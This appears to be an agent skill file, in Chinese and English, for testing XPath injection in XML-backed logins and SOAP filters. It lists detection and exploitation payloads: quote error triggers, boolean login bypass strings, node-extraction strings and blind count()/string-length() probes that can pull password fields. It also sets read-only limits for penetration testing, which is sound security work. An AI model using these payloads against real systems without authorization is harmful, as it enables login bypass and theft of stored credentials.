---
name: xpath-injection
description: >-
  XPath injection testing. Use when user input flows into an XPath query
  (XML-backed login, XML database lookups, SOAP filters) without escaping,
  allowing auth bypass or data extraction from the XML document.
---

> **网页流执行适配（落实 sec-workflow §0.1 铁律 #2 · 强制）**：完整约束见 `sec-workflow/references/playbook_contract.md` §网页流适配（secbrowser 唯一底座、RPC 单一真相源 `secbrowser-agent/references/api.md`、禁止手拼重放）。

> **本类 secbrowser 验证思路**：XPath 注入与 SQLi 同构（查询语言未转义），但**没有注释、没有 UNION、错误回显弱**——靠布尔/报错差分更稳。① 先确认入口是 XPath 语境：`//user[name='$u' and pw='$p']`、`/store/item[price<$p]` 这类表达式；报错里出现 `XPathException`/`expected ]`/`Unknown` 即信号。② 测：`'` 触错→确认表达式拼接；布尔绕过 `' or '1'='1`/`']|//user[1]|//*[` 提取；盲注 `' or count(//*)=N and '1'='1` 数节点。③ 判定：登录绕过成功、或响应内容随注入布尔翻转——**仅一次差分不为证**，需可稳定复现。④ 红线：只读探测，**不提取/落盘 XML 内敏感字段（密码、PII）**，不枚举全文档。

**执行契约（照 sec-workflow 执行）**：完整执行契约见 `sec-workflow/references/playbook_contract.md` §执行契约（载荷原样使用、落库前对照 checklist·CWE·OWASP·评级、对齐 `sec-report` §1.1）。

### 速查
- 触发关键词：XML 登录/查询、XPath 表达式、`//*`、SOAP 过滤、XML 数据库（eXist/MarkLogic）
- 核心检测：
```text
'                       # 触错，确认拼接
' or '1'='1             # 布尔绕过（登录）
']|//user[1]|//*[       # 节点提取（破坏原谓词）
' or count(//*)=N and '1'='1   # 盲注数节点
```
- 验证要点：
  - 单引号触错 → 确认未转义拼接（≠ SQLi，错误串是 XPath 解析错）
  - 登录框：`'` 报错后 `' or '1'='1` 能否以任意口令进入
  - 盲注：用 `count()`/`string-length()` 二分提取节点数/字段长度
  - 报错注入：`']|//user/*|//*[` 把其它节点拉进结果集

# SKILL: XPath Injection — Expert Attack Playbook

> **AI LOAD INSTRUCTION**: XPath injection = unescaped user input into an XPath query. Enables auth bypass and node extraction from the XML document. No comments, no UNION, weaker error reflection than SQLi — rely on boolean/error differential. Often sits behind XML-backed login forms and SOAP filters.

## 1. CORE CONCEPT

XPath 是 XML 文档的查询语言。若用户输入未转义地拼进 `//user[name='$u' and pw='$p']`：
- 破坏谓词结构可实现**认证绕过**（返回所有节点，第一个即匹配）
- 破坏路径可**提取其它节点数据**（类似 SQLi 的 UNION/盲注）

与 SQLi 的关键差异：XPath **无注释符、无 UNION、无跨表**，错误回显通常只是解析异常（`expected ]`、`Unknown operator`）。

## 2. DETECTION & PAYLOADS

### Error trigger (confirm concatenation)
```text
'                  # -> XPathException / "expected ]" / parser error
```

### Boolean bypass (auth)
```text
' or '1'='1        # predicate becomes ... or '1'='1'] -> matches all
' or 1=1 or 'a'='a
```

### Node extraction (break out of predicate)
```text
']|//user[1]|//*[     # pull first user node into result set
' or //user[1]/pw or 'a'='a    # exfil field into matched row
```

### Blind (count nodes)
```text
' or count(//user)=5 and '1'='1      # true/false differential
' or string-length(//user[1]/pw)>8 and '1'='1
```

## 3. TESTING CHECKLIST
```
□ 入口确认是 XPath 语境（错误串含 XPath 解析异常，而非 SQL）
□ ' 是否触错（确认拼接）
□ 登录框：' or '1'='1 是否绕过口令
□ 盲注：count()/string-length() 二分差分
□ 报错注入：]|//*[ 拉取其它节点
□ XML 属性 vs 元素节点两种上下文都试
```

> 判定硬门槛：必须有**可稳定复现**的登录绕过或内容差分；单点错误串不等于可利用。红线：只读探测，**不提取/落盘密码、PII 等敏感字段**，不枚举全文档。
